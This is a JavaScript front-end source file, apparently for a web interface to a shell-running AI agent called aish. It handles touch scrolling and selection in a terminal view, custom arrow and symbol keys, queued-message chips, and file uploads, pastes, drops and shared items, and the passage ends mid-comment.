// so the page behind the console never moves. Wired once on the persistent
// #pty-screen, guarded by consoleOpen. (#151 follow-up)
//
// Text selection (#151 follow-up): we ONLY hijack a real finger DRAG. A tap, double-tap, or
// stationary long-press is never preventDefault'd, so iOS's own selection
// gestures (double-tap a word, long-press) fire untouched on the DOM-rendered
// rows (user-select re-enabled for touch in style.css). Once something IS
// selected we stand down entirely, so dragging the selection handles extends it
// and the selection survives for Copy/Share. Nobody drags to scroll after
// holding/double-tapping, so "a plain drag = scroll" has no false positives.
(() => {
  const screen = $("pty-screen");
  const SLOP = 10; // px of travel before a touch is judged a deliberate scroll drag
  const HOLD_MS = 650; // stationary hold that turns on Select mode — kept just
                       // past iOS's ~500ms long-press so the rows are still
                       // user-select:none through its window (iOS won't grab it)
  let touchY = 0, startX = 0, startY = 0, scrolling = false;
  let selAnchor = null; // collapsed caret Range where a select-mode drag began
  // Hold-to-select: a stationary hold turns ON the same Select mode the chip
  // gives (crosshair, paint, handles). A scroll drag that starts moving before
  // the timer fires cancels it, so scrolling wins whenever the finger is moving;
  // to leave Select mode and scroll again, tap the Select chip (it glows) or Copy.
  let holdTimer = 0, touching = false;
  let heldLink = false; // this hold raised the link menu — the lift belongs to it

  // The text caret under a screen point (WebKit vs standard spelling).
  const caretAt = (x, y) => {
    if (document.caretRangeFromPoint) return document.caretRangeFromPoint(x, y);
    if (document.caretPositionFromPoint) {
      const p = document.caretPositionFromPoint(x, y);
      if (!p) return null;
      const r = document.createRange(); r.setStart(p.offsetNode, p.offset); r.collapse(true); return r;
    }
    return null;
  };
  // Paint the selection from the drag's anchor caret to the caret under the
  // finger, ordering the two so the range is valid whichever way you drag.
  const paintTo = (x, y) => {
    const focus = caretAt(x, y);
    if (!selAnchor || !focus) return;
    const range = document.createRange();
    if (selAnchor.compareBoundaryPoints(Range.START_TO_START, focus) <= 0) {
      range.setStart(selAnchor.startContainer, selAnchor.startOffset);
      range.setEnd(focus.startContainer, focus.startOffset);
    } else {
      range.setStart(focus.startContainer, focus.startOffset);
      range.setEnd(selAnchor.startContainer, selAnchor.startOffset);
    }
    const s = window.getSelection(); s.removeAllRanges(); s.addRange(range);
  };

  screen.addEventListener("touchstart", (e) => {
    if (e.touches.length !== 1) { scrolling = false; selAnchor = null; return; }
    const t = e.touches[0];
    if (consoleSelectMode) {
      e.preventDefault(); // keep the touch from reaching tmux/scroll — we own it
      const sel = window.getSelection();
      // If a selection already exists, a touch near either END grabs THAT handle
      // and re-anchors on the opposite (fixed) end — so you adjust one side
      // independently, like iOS's selection handles, instead of restarting.
      if (sel && !sel.isCollapsed && sel.rangeCount) {
        const range = sel.getRangeAt(0);
        const rects = range.getClientRects();
        if (rects.length) {
          const first = rects[0], last = rects[rects.length - 1];
          const startPt = { x: first.left, y: first.top + first.height / 2 };
          const endPt = { x: last.right, y: last.top + last.height / 2 };
          const d = (p) => Math.hypot(t.clientX - p.x, t.clientY - p.y);
          const dStart = d(startPt), dEnd = d(endPt);
          const GRAB = 60; // generous touch target around each handle
          if (Math.min(dStart, dEnd) <= GRAB) {
            const grabStart = dStart <= dEnd;
            const fixed = range.cloneRange();
            fixed.collapse(!grabStart); // pin the opposite end; drag moves this one
            selAnchor = fixed;
            return; // keep the selection; touchmove drags the grabbed handle
          }
        }
      }
      // No selection, or a touch away from both handles → start a fresh region.
      selAnchor = caretAt(t.clientX, t.clientY);
      if (sel) sel.removeAllRanges();
      return;
    }
    touchY = t.clientY; startX = t.clientX; startY = t.clientY; scrolling = false;
    // Hold still ~0.5s (no scroll drag claimed it first) → turn ON Select mode,
    // anchored here so the SAME finger can drag on to paint. A move past SLOP
    // before then cancels it (see touchmove), so a real scroll is never caught.
    touching = true;
    clearTimeout(holdTimer);
    holdTimer = setTimeout(() => {
      if (!touching || scrolling || consoleSelectMode || !consoleOpen) return;
      if (navigator.vibrate) { try { navigator.vibrate(10); } catch (err) { /* ignore */ } }
      // A hold that landed ON a URL asks where to open it instead; anywhere
      // else the gesture still means Select mode. consoleHoldAt decides and
      // opens the menu, so there is one answer to "was that a link?" and the
      // tap's link provider is the thing that gives it.
      if (consoleHoldAt(consoleTerm, screen, startX, startY) === "link") {
        touching = false;
        heldLink = true; // so the lift is swallowed below, as Select mode's is
        return;
      }
      setConsoleSelectMode(true);
      selAnchor = caretAt(startX, startY);
    }, HOLD_MS);
  }, { passive: false });
  screen.addEventListener("touchmove", (e) => {
    if (!consoleOpen || e.touches.length !== 1) return;
    const t = e.touches[0];
    if (consoleSelectMode) {
      // Paint an arbitrary region from finger position — independent of tmux,
      // which touch can't drive as a drag.
      e.preventDefault();
      if (!selAnchor) { selAnchor = caretAt(t.clientX, t.clientY); return; }
      paintTo(t.clientX, t.clientY);
      return;
    }
    // NOT in select mode → a finger drag scrolls; scrolling must never be
    // wedged off.
    if (!scrolling) {
      if (Math.abs(t.clientX - startX) < SLOP && Math.abs(t.clientY - startY) < SLOP) return;
      scrolling = true;
      clearTimeout(holdTimer); // moved before the hold armed → it's a scroll
      touchY = t.clientY; // anchor here so the SLOP travel isn't scrolled in one jump
      // A deliberate scroll drag: drop any leftover selection so it can't stand
      // the handler down (a stale selection used to freeze scrolling).
      const s = window.getSelection && window.getSelection();
      if (s && s.rangeCount) s.removeAllRanges();
    }
    e.preventDefault(); // the swipe drives the terminal, not the page
    const y = t.clientY;
    const deltaY = touchY - y; // natural: swipe up → wheel down (toward newer)
    touchY = y;
    if (!deltaY) return;
    // Dispatch on the touched element so it routes through xterm's own wheel
    // listeners (scrollback OR mouse-mode forwarding), same as a desktop wheel.
    (e.target || screen).dispatchEvent(
      new WheelEvent("wheel", { deltaY, deltaMode: 0, bubbles: true, cancelable: true })
    );
  }, { passive: false });
  const end = (e) => {
    // In Select mode, swallow the lift so iOS doesn't synthesize a click that
    // re-focuses the textarea (bringing the keyboard back). The focus guard
    // above is the backstop; this avoids the flash.
    //
    // A hold that raised the LINK MENU swallows it for a sharper reason,
    // measured in a real Chrome: the synthesised click lands on whatever is
    // under the finger, which is now the menu's own scrim — so the menu was
    // dismissed by the gesture that opened it, every time, and vanished before
    // it could be read. Near the bottom of the screen, where the menu is
    // clamped up under the finger, that stray click would land on a ROW and
    // open the link nobody chose.
    if ((consoleSelectMode || heldLink) && e && e.cancelable) e.preventDefault();
    // The menu may act now — except for this lift's OWN click, which is still
    // owed and is identified by the point the hold happened at.
    if (heldLink) consoleHoldEnded(startX, startY);
    heldLink = false;
    scrolling = false; selAnchor = null; touching = false; clearTimeout(holdTimer);
  };
  screen.addEventListener("touchend", end, { passive: false });
  screen.addEventListener("touchcancel", end);
})();

// Blink-style arrow pad (#148): ONE key you drag for direction — drag ↑/↓/←/→
// sends that arrow key, and holding in a direction repeats it (a compact d-pad
// instead of four chips, and it gives ← → which we lacked). Touch-only — the
// key row is hidden on desktop, where a real keyboard has arrows. A tap without
// a drag does nothing.
(() => {
  const btn = document.querySelector('.pty-keys button[data-key="arrows"]');
  if (!btn) return;
  const ARROW = { up: "\x1b[A", down: "\x1b[B", right: "\x1b[C", left: "\x1b[D" };
  const THRESH = 14;         // px before a direction registers
  const INITIAL_DELAY = 450; // hold this long before auto-repeat starts, so a
                             // quick swipe sends exactly ONE arrow, not two
  const NEAR_MS = 320, FAR_MS = 45; // repeat interval near vs far from the button
  const FAR_DIST = 170;      // distance (px, from the button) that reaches FAR_MS
  // Direction and distance are measured from the fixed touch-START point (no
  // re-anchoring), so "how far from the button" grows as you drag out — the
  // farther you hold, the faster it repeats.
  let ox = 0, oy = 0, dir = null, curDist = 0, timer = null;
  const dirOf = (dx, dy) => {
    if (Math.abs(dx) < THRESH && Math.abs(dy) < THRESH) return null;
    return Math.abs(dx) > Math.abs(dy) ? (dx > 0 ? "right" : "left") : (dy > 0 ? "down" : "up");
  };
  // A DOUBLE-TAP (two taps that sent no arrow) opens the dictation scratchpad —
  // free real estate on this key, since a tap without a drag does nothing.
  const DOUBLE_MS = 400;
  let pressed = false, lastTap = 0;
  const press = (d) => {
    if (d && consoleOpen) { pressed = true; consoleSend(ARROW[d]); consoleKeyFeedback(btn); }
  };
  const intervalFor = (dist) => {
    const t = Math.min(1, Math.max(0, (dist - THRESH) / (FAR_DIST - THRESH)));
    return Math.round(NEAR_MS - t * (NEAR_MS - FAR_MS)); // farther → shorter → faster
  };
  const clear = () => { clearTimeout(timer); timer = null; };
  const armRepeat = () => { // wait INITIAL_DELAY, then repeat, re-timed by distance each tick
    clear();
    timer = setTimeout(function tick() {
      if (!dir) return;
      press(dir);
      timer = setTimeout(tick, intervalFor(curDist));
    }, INITIAL_DELAY);
  };
  const stop = () => { clear(); dir = null; };
  btn.addEventListener("touchstart", (e) => {
    e.preventDefault();
    ox = e.touches[0].clientX; oy = e.touches[0].clientY; dir = null; curDist = 0; pressed = false; clear();
  }, { passive: false });
  btn.addEventListener("touchmove", (e) => {
    e.preventDefault();
    const dx = e.touches[0].clientX - ox, dy = e.touches[0].clientY - oy;
    curDist = Math.hypot(dx, dy);
    const d = dirOf(dx, dy);
    if (!d) { stop(); return; }                        // back near the button: cancel
    if (d !== dir) { dir = d; press(d); armRepeat(); } // new direction: one press, (re)start the delay
  }, { passive: false });
  btn.addEventListener("touchend", (e) => {
    e.preventDefault();
    stop();
    if (pressed) { lastTap = 0; return; } // a drag, not a tap
    const now = Date.now();
    if (now - lastTap < DOUBLE_MS) { lastTap = 0; consoleKeyFeedback(btn); openConsolePad(); }
    else lastTap = now;
  }, { passive: false });
  btn.addEventListener("touchcancel", stop);
})();

// Blink-style symbol keys (#153): each key shows a primary glyph with a smaller
// grey secondary above it. TAP → primary; swipe DOWN on the key → the grey
// secondary (armed while held, sent on release). A horizontal drag scrolls the
// row instead of sending anything. Injected before the copy/paste icons so they
// scroll together in the middle section.
function buildPtySymbols() {
  const mid = $("pty-syms");
  if (!mid || mid.dataset.built) return;
  // [primary (tap), secondary (swipe down)] — the iOS/Blink SmarterKeys set.
  const SYMS = [
    ["`", "~"], ["@", "#"], ["$", "^"], [";", ":"], ["-", "_"], ["=", "+"],
    ["[", "{"], ["]", "}"], ["\\", "|"], ["<", "*"], [">", '"'], ["/", "?"],
  ];
  const anchor = mid.firstChild; // the copy/paste buttons stay after the symbols
  for (const [s1, s2] of SYMS) {
    const b = document.createElement("button");
    b.type = "button"; b.className = "pty-sym";
    b.dataset.sym = s1; b.dataset.sym2 = s2;
    const top = document.createElement("span"); top.className = "pty-sym2"; top.textContent = s2;
    const bot = document.createElement("span"); bot.className = "pty-sym1"; bot.textContent = s1;
    b.append(top, bot);
    mid.insertBefore(b, anchor);
  }
  mid.dataset.built = "1";
}
buildPtySymbols();

// Swipe-down interaction for the symbol keys. Wired once on the mid container
// (delegation); copy/paste live here too but aren't .pty-sym, so they fall
// through to the .pty-keys click handler unchanged.
(() => {
  const mid = $("pty-syms");
  if (!mid) return;
  const DOWN = 12;    // px downward before the secondary arms
  const HSCROLL = 10; // px horizontal → treat as a row scroll, not a key press
  let cur = null, sx = 0, sy = 0, armed = false, scrolling = false;
  const arm = (on) => { armed = on; if (cur) cur.classList.toggle("sym-armed", on); };
  const reset = () => { if (cur) cur.classList.remove("sym-armed"); cur = null; armed = false; scrolling = false; };
  mid.addEventListener("touchstart", (e) => {
    const btn = e.target.closest(".pty-sym");
    if (!btn) { cur = null; return; }
    cur = btn; sx = e.touches[0].clientX; sy = e.touches[0].clientY; armed = false; scrolling = false;
  }, { passive: true });
  mid.addEventListener("touchmove", (e) => {
    if (!cur) return;
    const dx = e.touches[0].clientX - sx, dy = e.touches[0].clientY - sy;
    if (!scrolling && Math.abs(dx) > HSCROLL && Math.abs(dx) > Math.abs(dy)) {
      scrolling = true; arm(false); // horizontal wins → let the row scroll, cancel the key
    }
    if (scrolling) return; // native pan-x owns the horizontal scroll
    if (dy > DOWN && Math.abs(dy) > Math.abs(dx)) { e.preventDefault(); if (!armed) arm(true); }
    else if (armed && dy < DOWN) arm(false); // dragged back up before release
  }, { passive: false });
  mid.addEventListener("touchend", (e) => {
    if (cur && !scrolling) {
      // Cancel iOS's synthesized mouse/click: without this the button's
      // emulated mousedown steals focus from the xterm textarea AFTER our
      // focus() below, and iOS dismisses the soft keyboard on every key.
      e.preventDefault();
      consoleSend(armed ? cur.dataset.sym2 : cur.dataset.sym);
      consoleKeyFeedback(cur);
      if (consoleTerm) consoleTerm.focus();
    }
    reset();
  }, { passive: false });
  mid.addEventListener("touchcancel", reset);
})();

$("file-input").addEventListener("change", async () => {
  for (const file of $("file-input").files) await uploadFile(file);
  $("file-input").value = "";
});

$("photo-input").addEventListener("change", async () => {
  for (const file of $("photo-input").files) await uploadFile(file);
  $("photo-input").value = "";
});

// ---- message queue chips -------------------------------------------------
// A message sent while the agent is busy waits its turn; show it above the
// composer so it can be seen and cancelled (server-side dequeue).
function addQueueChip(text) {
  const list = $("queue-list");
  const chip = document.createElement("div");
  chip.className = "queue-chip";
  chip.dataset.text = text;
  chip.innerHTML =
    '<svg class="queue-ico" viewBox="0 0 24 24"><circle cx="12" cy="12" r="8" fill="none" stroke="currentColor" stroke-width="1.7"/><path d="M12 8v4.3l2.6 1.6" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"/></svg>' +
    '<span class="queue-body"><span class="queue-text"></span><span class="queue-sub">Queued · sends when aish finishes</span></span>' +
    '<button class="queue-edit" type="button" aria-label="edit queued message"><svg viewBox="0 0 24 24"><path d="M12 19.5h8" stroke="currentColor" stroke-width="1.8" stroke-linecap="round"/><path d="M15.5 5.2a1.7 1.7 0 0 1 2.4 2.4l-8.3 8.3-3.2.8.8-3.2z" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linejoin="round"/></svg></button>' +
    '<button class="queue-remove" type="button" aria-label="remove from queue"><svg viewBox="0 0 24 24"><path d="M7 7l10 10M17 7L7 17" stroke="currentColor" stroke-width="1.9" stroke-linecap="round"/></svg></button>';
  chip.querySelector(".queue-text").textContent = text;
  // Taking the chip away says the message will not be sent. Unreceipted that is
  // the most expensive lie in this file: the queue belongs to an agent that
  // runs shell commands, so a cancel that never landed means the thing you
  // withdrew RUNS, with nothing on screen still naming it. The chip goes back
  // ([ACK-LEDGER]) — and if the dequeue did land after all, the server's own
  // queue repaint drops it again on the next replay.
  const dequeue = () => act({ type: "dequeue", text }, {
    label: "cancelling that queued message",
    lost: () => addQueueChip(text),
  });
  chip.querySelector(".queue-remove").onclick = () => {
    dequeue();
    removeQueueChip(text);
  };
  // Edit: pull the message back into the composer to revise & resend (#14).
  chip.querySelector(".queue-edit").onclick = () => {
    dequeue();
    removeQueueChip(text);
    input.value = input.value ? `${text}\n${input.value}` : text;
    resizeInput();
    input.focus();
  };
  list.appendChild(chip);
  list.hidden = false;
  scrollToEnd();
}

function removeQueueChip(text) {
  const list = $("queue-list");
  const chip = [...list.children].find((c) => c.dataset.text === text);
  if (chip) chip.remove();
  if (!list.children.length) list.hidden = true;
}

// Every chip in the queue area belongs to ONE chat: it names a message that
// chat's agent is holding, and its Remove button dequeues from whatever session
// this client is viewing. So the whole area goes with the transcript.
//
// It used not to, and only for the message chips — the cwd card was already
// dropped here. A chip drawn while chat A was on screen therefore SURVIVED the
// switch to B and sat above B's composer, where "Remove" dequeued from B (a
// no-op) while A's message went on to run, and "Edit" pulled the text into B's
// composer while A still held its copy — one send away from running it twice,
// in two different chats. The server now re-sends the real queue on attach, so
// clearing here loses nothing: what comes back is the queue of the chat you
// actually landed in.
function clearQueueChips() {
  const list = $("queue-list");
  list.replaceChildren();
  list.hidden = true;
}

// A pending working-directory change (#92) shows as a single card pinned to the
// TOP of the queue — it applies first, before any queued messages. There is at
// most one; a second cd updates the existing card in place. Edit reopens the
// directory picker; Remove clears the pending change server-side.
function addCwdChip(path) {
  const list = $("queue-list");
  let chip = list.querySelector(".queue-chip.cwd");
  if (!chip) {
    chip = document.createElement("div");
    chip.className = "queue-chip cwd";
    chip.innerHTML =
      '<svg class="queue-ico" viewBox="0 0 24 24"><path d="M3.5 6.8a2 2 0 0 1 2-2h3.4l2 2.2h7.6a2 2 0 0 1 2 2v8.2a2 2 0 0 1-2 2h-13a2 2 0 0 1-2-2z" fill="none" stroke="currentColor" stroke-width="1.8"/></svg>' +
      '<span class="queue-body"><span class="queue-text"></span><span class="queue-sub">Queued · applies first</span></span>' +
      '<button class="queue-edit" type="button" aria-label="change queued directory"><svg viewBox="0 0 24 24"><path d="M12 19.5h8" stroke="currentColor" stroke-width="1.8" stroke-linecap="round"/><path d="M15.5 5.2a1.7 1.7 0 0 1 2.4 2.4l-8.3 8.3-3.2.8.8-3.2z" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linejoin="round"/></svg></button>' +
      '<button class="queue-remove" type="button" aria-label="cancel directory change"><svg viewBox="0 0 24 24"><path d="M7 7l10 10M17 7L7 17" stroke="currentColor" stroke-width="1.9" stroke-linecap="round"/></svg></button>';
    // Edit reopens the directory picker (#92) — selecting there re-sends `cd`,
    // which overwrites pending_cwd and re-emits, updating this same card.
    chip.querySelector(".queue-edit").onclick = () => openDirSheet();
    chip.querySelector(".queue-remove").onclick = () => {
      // Same claim, and this one moves the APPROVAL ROOT when it applies.
      act({ type: "dequeue_cwd" }, {
        label: "cancelling that directory change",
        lost: () => addCwdChip(path),
      });
      removeCwdChip();
    };
    list.insertBefore(chip, list.firstChild); // pinned above message chips
  }
  chip.querySelector(".queue-text").textContent = `Change directory to ${abbreviatePath(path)}`;
  list.hidden = false;
  scrollToEnd();
}

function removeCwdChip() {
  const list = $("queue-list");
  const chip = list.querySelector(".queue-chip.cwd");
  if (chip) chip.remove();
  if (!list.children.length) list.hidden = true;
}

// [COMPOSER-FILES-START]
// Three ways a file reaches the composer, one destination: the ＋ picker, a
// PASTE, and a DROP. The picker was the only one for a long time, which on a
// desktop is the slowest possible way to hand over the screenshot you just
// took — the clipboard already holds it.
//
// What a file is CALLED is decided here, once, for all three. A pasted
// screenshot arrives as a Blob with an empty name (and Chrome's "image.png" is
// barely better), while /upload refuses an empty or dot-leading name — so a
// nameless paste would have failed with "invalid file name" and looked like the
// paste itself was unsupported.
function uploadName(file) {
  const given = (file.name || "").trim();
  if (given && !given.startsWith(".") && given !== "image.png") return given;
  const ext = ((file.type || "").split("/")[1] || "bin")
    .replace(/[^a-z0-9]/gi, "").slice(0, 5) || "bin";
  const stamp = new Date().toISOString().slice(0, 19).replace(/[:T]/g, "-");
  return `pasted-${stamp}.${ext}`;
}

// The files on a clipboard or a drag, from either of the two APIs that carry
// them (`.files` everywhere current; `.items` for the Safari versions that only
// populate that one).
function transferFiles(data) {
  if (!data) return [];
  if (data.files && data.files.length) return Array.from(data.files);
  return Array.from(data.items || [])
    .filter((item) => item.kind === "file")
    .map((item) => item.getAsFile())
    .filter(Boolean);
}

// Paste is ADDITIVE and never calls preventDefault. Copying a chart out of a
// spreadsheet, or an image off a web page, puts BOTH an image and text on the
// clipboard; swallowing the event to take the image would silently drop the
// text the owner may well have been after. So the files become attachments and
// the browser's own text paste still runs — nothing on the clipboard is lost.
// (The composer is a <textarea>, where a file paste has no default behaviour of
// its own, so there is nothing to suppress.)
async function onInputPaste(event) {
  for (const file of transferFiles(event.clipboardData)) await uploadFile(file);
}
// [COMPOSER-FILES-END]

// [FILE-DROP-START]
// Dropping a file onto a web page NAVIGATES to it by default — the chat would
// simply disappear, replaced by the image, with the draft gone. So every
// dragover carrying files is prevented; that is what makes the drop ours.
// Bound on the window rather than the composer: aiming at a one-line box is a
// worse target than the whole conversation, and the highlight says where it
// will land either way.
function fileDrag(event) {
  return Array.from(event.dataTransfer ? event.dataTransfer.types || [] : [])
    .includes("Files");
}

function installFileDrop(target, body) {
  let depth = 0; // dragenter/leave fire per element crossed, not per window
  const show = (on) => body.classList.toggle("dropping", on);
  target.addEventListener("dragenter", (event) => {
    if (!fileDrag(event)) return;
    depth++;
    show(true);
  });
  target.addEventListener("dragover", (event) => {
    if (fileDrag(event)) event.preventDefault();
  });
  target.addEventListener("dragleave", () => {
    depth = Math.max(0, depth - 1);
    if (!depth) show(false);
  });
  target.addEventListener("drop", async (event) => {
    depth = 0;
    show(false);
    if (!fileDrag(event)) return;
    event.preventDefault();
    for (const file of transferFiles(event.dataTransfer)) await uploadFile(file);
  });
}
// [FILE-DROP-END]

async function uploadFile(file) {
  const query = new URLSearchParams({ name: uploadName(file) });
  if (token) query.set("token", token);
  let response;
  try {
    response = await fetch(`${BASE}upload?${query}`, { method: "POST", body: file });
  } catch {
    showToast(`upload failed: ${file.name}`);
    return;
  }
  if (!response.ok) {
    const body = await response.json().catch(() => ({}));
    showToast(`upload failed: ${body.error || response.status}`);
    return;
  }
  const { path } = await response.json();
  // Name it from the path the SERVER chose: a second cat.png is stored as
  // cat-1.png, and a chip still reading "cat.png" would name the wrong file.
  const name = path.split("/").pop() || uploadName(file);
  attachments.push({ name, path });
  insertEmbedAtCaret(name);
  renderAttachments();
}

// [EMBED-AT-CARET-START]
// A file joins the message WHERE YOU ARE TYPING (#233) — but only when that is
// somewhere you actually are.
//
// ATTACHING AT THE END IS STILL A PHOTO ON ITS OWN LINE, and that correction
// matters more than the feature. Writing a question and then tapping ＋ leaves
// the caret at the end, which is the ordinary way every attachment has ever
// been made — and the first version put the reference on that same line, so an
// ordinary photo came out rendered at text height. A smudge, in place of the
// thumbnail that used to be there (#234). The end of the message is not "inside
// the sentence"; it is the end.
//
// So: a caret with nothing but whitespace after it appends a BLOCK — its own
// line, its own big picture, exactly as before. Inline is what you get when the
// cursor is genuinely in the middle of what you wrote, which is a deliberate
// act and the only case position was ever the point of.
//
// Two rules keep the inline case from being annoying: it never lands mid-word
// (a space on whichever side lacks one), and an EMPTY composer gets nothing —
// a photo sent with no words is a whole message by itself, the server appends
// the reference on send, and typing one in just to delete it is a step nobody
// asked for.
function insertEmbedAtCaret(name) {
  if (!input.value.trim()) return;
  const at = input.selectionStart ?? input.value.length;
  const before = input.value.slice(0, at);
  const after = input.value.slice(at);
  if (!after.trim()) {
    // At the end: a block, on its own line, like every attachment before this.
    input.value = `${before.replace(/\s+$/, "")}\n![[${name}]]`;
    const caret = input.value.length;
    input.setSelectionRange(caret, caret);
  } else {
    const embed =
      (before && !/\s$/.test(before) ? " " : "") +
      `![[${name}]]` +
      (/^\s/.test(after) ? "" : " ");
    input.value = before + embed + after;
    const caret = before.length + embed.length;
    input.setSelectionRange(caret, caret);
  }
  resizeInput();
  saveDraft();
}
// [EMBED-AT-CARET-END]

// [SHARES-START]
// What the iPhone share sheet handed over. The server holds the inbox and is
// the only writer of it; this reconciles the composer against whatever the last
// `hello`/`shared` said and never keeps its own copy — two devices claiming
// from one inbox is the normal case (phone shares it, laptop uses it), and a
// local list would drift the moment the other one claimed something.
//
// A shared FILE is attached to your next message straight away. It used to be a
// chip you had to TAP first, on the theory that a share landing mid-sentence
// must not join a message you were already writing. That theory cost a real
// send: the strip sits in the composer's attachment zone, so it reads as
// already attached — you type a prompt, press send, and only the words go. The
// file was still sitting in the inbox, correctly, and completely uselessly.
//
// The safety property was never about the tap. It is that a share starts
// NOTHING: no session, no model call. That is enforced on the server and is
// untouched by attaching it here — you still write the prompt, you still press
// send, and the ✕ still takes it back out.
//
// Shared TEXT stays a chip, because there is no equivalent of ✕ for text that
// has appended itself to a half-written sentence.
//
// Consumed on SEND, not on attach: close the tab without sending and the item
// is still waiting next time, rather than silently spent.
let sharesPainted = false; // a later arrival is news; the first paint is not

function renderShares(items) {
  // The server's list is the truth, including "the other device used it".
  const live = new Set(items.map((item) => item.id));
  const kept = attachments.filter((a) => !a.share || live.has(a.share));
  let touched = kept.length !== attachments.length;
  attachments = kept;

  for (const item of items) {
    if (item.path && !attachments.some((a) => a.share === item.id)) {
      attachments.push({
        name: item.name || item.path.split("/").pop(),
        path: item.path,
        share: item.id, // what makes it releasable on send, and revocable above
      });
      touched = true;
      if (sharesPainted) {
        showToast(`${item.name} attached — shared from ${item.source || "your phone"}`);
      }
    }
    if (item.text) takeSharedText(item);
  }
  if (touched) renderAttachments();
  sharesPainted = true;
  openChatForFreshShares(items);
}

// Shared TEXT goes into the composer, appended at the END with a separator.
//
// Not at the cursor, and without stealing focus: this is not something the
// owner just asked for with a keystroke, it is an arrival, and inserting at the
// cursor could split a word while focusing would throw the keyboard up on a
// phone unasked. Appending cannot destroy anything — whatever was already there
// is still there, with the link after it.
//
// It is consumed IMMEDIATELY, unlike a file. The asymmetry is not an oversight:
// a file lives in an attachment chip that is NOT persisted, so it has to stay
// in the inbox until the message is actually sent or a reload would lose it,
// while text lands in the draft, which IS persisted. One principle — consume it
// once it is somewhere it cannot be lost — and two answers.
//
// The ledger is what keeps a repaint from appending the same link twice: `hello`
// repeats the inbox on every connect, and a `share_drop` that never lands leaves
// the item exactly where it was.
const textTaken = new Set();

function takeSharedText(item) {
  if (textTaken.has(item.id)) return;
  // Terminal mode's composer is a shell command line; a URL appended to it
  // would be nonsense. Leave the item in the inbox — the next repaint, or the
  // next time the app is opened, finds it again.
  if (cmdMode) return;
  textTaken.add(item.id);
  composerAppend(item.text);
  if (sharesPainted) {
    showToast(`link from ${item.source || "your phone"} added`);
  }
  dropShare(item.id);
}

function composerAppend(text) {
  // On its OWN LINE, not after a space: a shared link is somebody else's words
  // arriving in the middle of yours, and a line of its own is what makes the
  // two tellable apart at a glance in a long prompt. Trailing spaces are taken
  // with it, or the line you were writing keeps an invisible tail.
  const current = input.value.replace(/[ \t]+$/, "");
  const gap = !current || current.endsWith("\n") ? "" : "\n";
  input.value = current + gap + text;
  // The input event is what saves the draft, re-measures the box (a second line
  // makes it taller) and updates the suggestion popover — everything a
  // keystroke would have done.
  input.dispatchEvent(new Event("input", { bubbles: true }));
}

// A share posted with `chat=new` wants its own conversation instead of landing
// on top of whatever was last open. It rides on the ITEM rather than on the
// launch URL because iOS will not open an installed web app at an address of
// your choosing — `webapp://…/?new` starts the app and drops the query — so
// `?new` ([OPEN-NEW]) can only ever work for a browser tab or a second Home
// Screen icon. This works however the app was opened.
//
// The attachment is NOT re-done afterwards: attachments deliberately survive a
// session switch, so whatever was just attached rides into the new chat. That
// also makes this failure-tolerant — if the new chat never arrives, the file is
// still attached to the chat you are in, which is the old behaviour and not a
// loss.
//
// The decision is taken against the chat the app is LANDING on, and that chat
// is not known until its transcript has landed (#393). The share sheet's normal
// case is a share arriving while nothing is connected; the app then opens, and
// the server sends `hello` (which carries the inbox) and, as a separate later
// message, the `replay` that paints the transcript. Asking the DOM inside the
// hello answered about a transcript that had not arrived: "empty, nothing to
// leave behind", the old chat painted over the top, and the item was already
// ledgered as honoured, so nothing later recovered it — spent, not delayed.
//
// So a fresh item is PARKED until the view holds a server paint of the current
// chat. `viewFp` is that fact and already has an owner ([REPLAY-LANDING], L4):
// it is the claim that the DOM equals a server replay of `currentSession`, a
// hello for another chat resets it, and a mirror or boot paint never stamps it.
// The socket's replay then settles what was parked. The ledger is written only
// in the step that acts on the intent, so a decision that cannot be taken yet
// degrades to "late" — the next hello and its replay honour it — never to lost.
//
// Deliberately NOT retried when the `new` request goes unreceipted: the ack
// ledger's rule is that unreceipted means UNCONFIRMED, the chat may well have
// opened, and a second one is the spare empty row this whole rule exists to
// avoid. The ledger says so on screen and ＋ is one tap.
const freshHonoured = new Set(); // ids already acted on — a hello repeats them
let freshParked = []; // ids seen before the landing chat's transcript had arrived

function openChatForFreshShares(items) {
  const fresh = items
    .filter((item) => item.fresh && !freshHonoured.has(item.id))
    .map((item) => item.id);
  // The server's latest list REPLACES what was parked: an item claimed on the
  // other device while the replay was in flight must not open a chat for nobody.
  if (!viewFp) { freshParked = fresh; return; }
  freshParked = [];
  honourFreshShares(fresh);
}

// The socket's replay has landed ([REPLAY-LANDING] stamped the claim), so the
// transcript on screen is the chat these shares are landing on. Called from
// the socket dispatch, beside `serverPainted` — the same fact, and the ONE path
// every hello's replay takes (server.py `_show` sends the pair, in that order).
function settleFreshShares() {
  if (!freshParked.length || !viewFp) return;
  const ids = freshParked;
  freshParked = [];
  honourFreshShares(ids);
}

function honourFreshShares(ids) {
  if (!ids.length) return;
  // Nothing to leave behind: opening a new chat from an unused one just leaves
  // an empty row in the rail and looks like the button misfired — the share is
  // already in a chat of its own. Otherwise ALL of them ride into ONE chat:
  // sharing three photos then opening aish means one new chat holding three,
  // not three chats holding one each and two of them empty.
  if (!transcriptIsEmpty()) requestNewChat();
  for (const id of ids) freshHonoured.add(id);
}

// The server owns the inbox, so removal is a request, not a local splice. The
// repaint arrives as the `shared` broadcast that follows — including on the
// OTHER device, whose copy of this chip must go too.
function dropShare(id, lost) {
  act({ type: "share_drop", id }, { label: "clearing that shared item", lost });
}

// A message that has gone consumes the shared items it carried. Plain `send`,
// not `act`: if this is the request that goes missing, the item stays in the
// inbox and is offered again — which is precisely what "we don't know whether
// it was used" should look like. The opposite failure, quietly spending a
// share that never went anywhere, is the one with nothing on screen to notice.
function releaseSentShares(sent) {
  for (const attachment of sent) {
    if (attachment.share) send({ type: "share_drop", id: attachment.share });
  }
}
// [SHARES-END]

// Which attachments can be shown as a picture. Deliberately the same set the
// server will deliver natively (backends.IMAGE_SUFFIXES) — /file answers 415
// for anything else, and a chip that asked for one would flash a broken image.
const ATTACH_IMAGE_RE = /\.(png|jpe?g|gif|webp)$/i;

function renderAttachments() {
  const box = $("attachments");
  box.replaceChildren();
  box.hidden = !attachments.length;
  attachments.forEach((attachment, i) => {
    const chip = document.createElement("span");
    chip.className = "attach-chip";
    // A thumbnail, not just a filename — and it does two jobs. You can see
    // WHICH photo is about to go (a name like IMG_4021.jpg identifies nothing),
    // and the bytes are fetched NOW, while you are still typing, through the
    // same /file URL the sent bubble will use. That second job is why the photo
    // appears the instant you press send: on a phone over a tunnel a
